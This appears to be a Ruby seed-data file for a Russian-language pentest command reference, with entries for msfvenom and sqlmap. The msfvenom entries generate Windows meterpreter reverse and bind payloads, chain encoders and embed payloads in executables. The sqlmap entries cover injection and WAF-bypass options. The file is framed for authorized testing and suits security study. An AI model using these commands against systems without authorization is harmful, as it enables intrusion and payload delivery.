add_commands "msfvenom", [
  {
    title: "Пользовательский shellcode через stdin",
    body: "cat {{payload_file}} | ./msfvenom -p - -a x86 --platform win -e x86/shikata_ga_nai -f raw",
    description: "Передать готовый бинарный payload в Msfvenom через stdin, преобразовать его как x86 Windows shellcode с shikata_ga_nai и получить сырые байты.",
    context: "-p - читает payload из stdin, -a задаёт архитектуру, --platform — целевую ОС, -e — кодировщик, -f raw — отсутствие контейнера исполняемого файла. Используйте для подготовки собственного shellcode в авторизованной лаборатории. Кодирование не является гарантией обхода защитных средств.",
    theme: "exploitation", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Payload с исключением bad characters",
    body: "msfvenom -p {{payload}} LHOST={{lhost}} LPORT={{lport}} -b '\\x00\\xff' -f raw -o {{output}}",
    description: "Сгенерировать raw payload так, чтобы в результате не было байтов, ломающих конкретный протокол или уязвимый парсер.",
    context: "-b '\\x00\\xff' запускает автоматический подбор кодирования без указанных байтов. Список bad chars определяется анализом уязвимости, а не копируется бездумно. Проверяйте итоговые байты перед использованием.",
    theme: "exploitation", complexity: "advanced", risk: "intrusive"
  },
  {
    title: "Windows x64 payload в собственном PE-шаблоне",
    body: "msfvenom -p windows/x64/meterpreter/bind_tcp LPORT={{lport}} -x {{template_file}} -f exe-only -o {{output}}",
    description: "Встроить x64 Windows payload в заранее подготовленный 64-битный PE-шаблон и сохранить исполняемый файл.",
    context: "-x задаёт PE-шаблон, а exe-only сохраняет только код без попытки сохранить исходное поведение шаблона. Официальная документация рекомендует exe-only для x64. Не путайте с -k: сохранение поведения шаблона через новый поток надёжно преимущественно для старых x86-систем.",
    theme: "exploitation", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Последовательная обработка payload несколькими кодировщиками",
    body: "msfvenom -p windows/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f raw -e x86/shikata_ga_nai -i 3 | \\\nmsfvenom -p - -a x86 --platform windows -e x86/countdown -i 2 -f raw | \\\nmsfvenom -p - -a x86 --platform windows -f exe -o {{output}}",
    description: "Передать результат между тремя процессами: создать x86 payload, применить два преобразования и упаковать итог в PE executable.",
    context: "Каждый следующий вызов читает сырые байты через -p -, поэтому архитектура и платформа указываются повторно. Конструкция нужна для изучения преобразований shellcode; многократное кодирование увеличивает размер и не заменяет анализ детектирования.",
    theme: "exploitation", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Преобразование готового raw shellcode в C-массив",
    body: "cat {{payload_file}} | msfvenom -p - -a x64 --platform linux -f c > {{output}}",
    description: "Преобразовать существующие Linux x64 байты в C-строку для встраивания в исходный код собственного исследовательского проекта.",
    context: "Входной файл должен уже содержать raw shellcode соответствующей архитектуры. Перенаправление > сохраняет C-представление; -f c не создаёт самостоятельную программу, а формирует фрагмент для исходника.",
    theme: "exploitation", complexity: "advanced", risk: "intrusive"
  },
  {
    title: "NOP sled и bad characters для разработки эксплойта",
    body: "msfvenom -p {{payload}} -a x86 --platform windows -b '\\x00' -n 32 -f raw -o {{output}}",
    description: "Добавить 32 NOP-инструкции перед payload и одновременно исключить NUL-байты из результата.",
    context: "-n задаёт длину NOP sled, а -b активирует подбор кодирования. Это конструкция для отладки собственного эксплойта: размер и необходимость NOP sled определяются целевой уязвимостью.",
    theme: "exploitation", complexity: "expert", risk: "intrusive"
  }
]

add_commands "sqlmap", [
  {
    title: "Произвольная точка инъекции в сохранённом запросе",
    body: "sqlmap -r {{request_file}} --batch --level=3 --risk=1 --parse-errors",
    description: "Проверить точку, обозначенную символом * непосредственно внутри HTTP-запроса, и выводить распознанные ошибки СУБД.",
    context: "Откройте копию исходного запроса и поставьте * в нужном значении заголовка, Cookie, URI или тела. Маркер * особенно полезен, когда обычный автоматический разбор параметров не подходит. --level=3 расширяет проверки до User-Agent и Referer, а --risk=1 сохраняет минимальный риск.",
    theme: "web", complexity: "advanced", risk: "active"
  },
  {
    title: "Только POST-параметры с исключением служебных полей",
    body: "sqlmap -r {{request_file}} --param-filter=POST --param-exclude='token|session' --skip-static --batch",
    description: "Ограничить тестирование POST-параметрами, исключить token/session и пропустить поля, значения которых не влияют на ответ.",
    context: "Комбинация уменьшает число запросов в больших формах. --param-exclude принимает регулярное выражение, --param-filter=POST игнорирует GET/Cookie/headers, а --skip-static отсекает наблюдаемо нединамические параметры.",
    theme: "web", complexity: "advanced", risk: "active"
  },
  {
    title: "Только boolean и time-based blind",
    body: "sqlmap -u '{{url}}' -p {{parameter}} --technique=BT --time-sec=3 --batch",
    description: "Сосредоточиться на boolean-based и time-based blind проверках одного параметра с задержкой три секунды.",
    context: "B означает boolean-based blind, T — time-based blind. Ограничение --technique полезно, если ответы не возвращают содержимое запроса. --time-sec влияет на задержку DBMS; уменьшение требует стабильного канала и контроля ложных срабатываний.",
    theme: "web", complexity: "advanced", risk: "active"
  },
  {
    title: "Ручная настройка UNION-исследования",
    body: "sqlmap -u '{{url}}' -p {{parameter}} --technique=U --union-cols=5-12 --union-char=NULL --batch",
    description: "Ограничить проверку UNION query injection диапазоном 5–12 столбцов и задать NULL в качестве значения столбцов.",
    context: "Применяйте после ручного подтверждения SQL injection. --union-cols сокращает перебор, --union-char задаёт маркер для определения числа столбцов. Не используйте произвольный диапазон без понимания схемы запроса.",
    theme: "web", complexity: "expert", risk: "active"
  },
  {
    title: "Пользовательские prefix и suffix для известного контекста SQL",
    body: %q{sqlmap -u '{{url}}' -p {{parameter}} --prefix "')" --suffix "AND ('abc'='abc" --batch},
    description: "Закрыть известную скобочно-строковую конструкцию перед payload и завершить выражение после него.",
    context: "Это пример из официального руководства для контекста вроде WHERE id=('значение') AND ... . Prefix и suffix подбираются из реального SQL-контекста; неправильная пара приведёт к ложным отрицательным результатам.",
    theme: "web", complexity: "expert", risk: "active"
  },
  {
    title: "Second-order SQL injection с двумя HTTP-запросами",
    body: "sqlmap -r {{first_request}} --second-req {{second_request}} --batch --parse-errors",
    description: "Отправить payload первым запросом, а ответ проверить вторым сохранённым HTTP-запросом.",
    context: "Подходит, когда введённые данные сохраняются, а эффект проявляется на другой странице. Первый request файл содержит точку внедрения, --second-req задаёт запрос чтения результата. Для простого перехода на другую URL также существует --second-url.",
    theme: "web", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Динамический MD5-параметр через --eval",
    body: "SQLMAP_UNSAFE_EVAL=1 sqlmap -u '{{url}}' --eval=\"import hashlib;hash=hashlib.md5(id.encode()).hexdigest()\" --batch",
    description: "Перед каждым запросом вычислять MD5 от текущего значения id и помещать результат в параметр hash.",
    context: "Официальный пример зависимых параметров. --eval выполняет произвольный Python, поэтому новые версии SQLMap требуют SQLMAP_UNSAFE_EVAL=1. Запускайте только собственный проверенный код: значение eval никогда не должно приходить из недоверенного конфигурационного файла.",
    theme: "web", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Цепочка tamper-преобразований",
    body: "sqlmap -r {{request_file}} --tamper='between,randomcase' --batch --parse-errors",
    description: "Последовательно преобразовать payload встроенными tamper-скриптами between и randomcase для проверки устойчивости входной фильтрации.",
    context: "Скрипты перечисляются через запятую и применяются как цепочка. Это инструмент авторизованной проверки WAF/фильтров, а не универсальный обход: сохраняйте исходные запросы, оценивайте изменения и возможные ложные результаты.",
    theme: "web", complexity: "expert", risk: "intrusive"
  },
  {
    title: "Blind-проверка с NULL connection",
    body: "sqlmap -u '{{url}}' -p {{parameter}} --technique=B --null-connection --threads=3 --batch",
    description: "Сравнивать размеры boolean-ответов через HEAD/Range без загрузки полного тела и ограничить работу тремя потоками.",
    context: "--null-connection экономит трафик, если сервер поддерживает HEAD или Range. SQLMap автоматически пропускает эту оптимизацию при несовместимых настройках. Для нестабильного приложения сначала используйте один поток.",
    theme: "web", complexity: "advanced", risk: "active"
  },
  {
    title: "Воспроизводимый повтор без старой сессии",
    body: "sqlmap -r {{request_file}} --flush-session --fresh-queries --parse-errors --batch",
    description: "Очистить сохранённое состояние цели и игнорировать ранее кэшированные результаты запросов.",
    context: "Полезно после изменения приложения или конфигурации проверки. --flush-session удаляет состояние текущей цели, --fresh-queries отключает повторное использование сохранённых результатов. Не применяйте без необходимости при длительном аудите.",
    theme: "reporting", complexity: "advanced", risk: "active"
  },
  {
    title: "HAR-журнал и ошибки DBMS для доказательств",
    body: "sqlmap -r {{request_file}} --har={{har_file}} --parse-errors --batch",
    description: "Записать HTTP-трафик проверки в HAR и вывести распознанные сообщения об ошибках DBMS.",
    context: "HAR помогает исследователю воспроизвести запросы и приложить доказательства к отчёту. Файл может содержать Cookie, токены и чувствительные данные; храните его как материалы с ограниченным доступом.",
    theme: "reporting", complexity: "advanced", risk: "active"
  },
  {
    title: "Проверка формы с отдельным обновлением CSRF-токена",
    body: "sqlmap -u {{url}} --csrf-token={{csrf_token}} --csrf-url={{csrf_url}} --csrf-retries=3 --batch",
    description: "Перед запросами получать свежий anti-CSRF токен с отдельной страницы и повторять получение при ошибках.",
    context: "--csrf-token задаёт имя поля, --csrf-url — страницу, откуда SQLMap извлекает значение. Подходит для авторизованной проверки форм с динамическими токенами; требуется корректная Cookie-сессия.",
    theme: "web", complexity: "expert", risk: "active"
  },
  {
    title: "Построение целей из OpenAPI/Swagger",
    body: "sqlmap --openapi={{openapi_file}} --openapi-base={{base_url}} --level=2 --risk=1 --batch",
    description: "Сформировать HTTP-запросы из спецификации OpenAPI и проверить её операции с ограниченным уровнем риска.",
    context: "--openapi принимает файл или URL спецификации, --openapi-base задаёт сервер, если в спецификации нет host. Сначала проверьте область операций: SQLMap может обратиться ко всем описанным endpoint.",
    theme: "web", complexity: "advanced", risk: "active"
  },
  {
    title: "GraphQL injection из сохранённого запроса",
    body: "sqlmap -r {{request_file}} --graphql --batch --parse-errors",
    description: "Активировать специализированную проверку GraphQL вместо обычного разбора только классического SQL.",
    context: "Используйте запрос с GraphQL operation и переменными. Опция --graphql включает соответствующий механизм в поддерживаемых версиях SQLMap; проверьте --hh вашей установленной версии.",
    theme: "web", complexity: "expert", risk: "active"
  }
]
